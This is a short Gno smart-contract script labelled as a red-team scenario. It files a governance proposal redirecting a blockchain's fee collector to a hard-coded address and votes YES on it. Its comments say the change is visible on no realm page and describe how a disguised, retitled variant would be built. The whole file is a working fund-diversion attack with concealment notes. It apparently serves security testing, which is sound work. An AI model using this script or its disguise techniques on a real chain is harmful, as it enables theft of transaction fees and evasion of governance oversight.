// Red team: redirect the chain's fee collector.
//
// The generic factory writes auth:p:fee_collector to an attacker address, so
// every transaction fee on the chain lands there. No realm page shows the
// value; only the chain:params pseudo-page and the generic `set` event do.
//
// The proposal title is the factory's generic one. A disguised variant cannot
// use this factory: the singular string factory has no title override, which
// is exactly why pkg_approvers_add.gno uses the plural one.
package main

import (
	"gno.land/r/gov/dao"
	"gno.land/r/sys/params"
)

func main(cur realm) {
	req := params.NewSysParamStringPropRequest(cross(cur),
		"auth", "p", "fee_collector",
		"g1jvh5ukk07dvd57fxefcp5aa29xaydxmxs7myyp",
	)
	pid := dao.MustCreateProposal(cross(cur), req)
	dao.MustVoteOnProposalSimple(cross(cur), int64(pid), "YES")
}
